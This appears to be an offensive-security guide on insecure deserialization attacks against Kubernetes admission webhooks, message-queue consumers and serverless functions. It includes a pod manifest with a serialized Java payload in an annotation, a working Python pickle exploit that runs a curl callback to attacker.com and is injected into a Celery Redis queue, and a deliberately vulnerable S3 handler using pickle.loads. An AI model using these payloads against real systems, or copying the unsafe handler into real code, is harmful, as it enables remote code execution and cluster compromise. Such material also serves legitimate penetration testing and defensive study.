# Modern Attack Vectors

### Kubernetes Admission Webhooks

Admission controllers deserialize `AdmissionReview` JSON. A webhook that passes
annotation or label values from the admission request to an unsafe deserializer
creates a cluster-level RCE vector.

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: test-pod
  annotations:
    config-data: "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH..."
spec:
  containers:
  - name: test
    image: nginx
```

The payload executes in the webhook's context, which typically has elevated cluster
permissions.

### Message Queue Consumers

Applications consuming from Kafka, RabbitMQ, SQS, or Redis often blindly
deserialize message payloads. Producer access lets you poison every consumer.

```python
import redis, pickle, os

class Exploit:
    def __reduce__(self):
        return (os.system, ('curl http://attacker.com/callback',))

r = redis.Redis(host='target-redis', port=6379)
r.lpush('celery', pickle.dumps({
    'body': pickle.dumps(Exploit()),
    'content-type': 'application/x-python-serialize',
}))
```

### Serverless Triggers

Serverless functions deserializing event payloads from S3, SNS, or SQS are
vulnerable when the event source is attacker-controllable (e.g., public upload).

```python
def handler(event, context):
    obj = s3.get_object(Bucket=event['Records'][0]['s3']['bucket']['name'],
                        Key=event['Records'][0]['s3']['object']['key'])
    data = pickle.loads(obj['Body'].read())  # RCE if attacker uploads to bucket
```

---
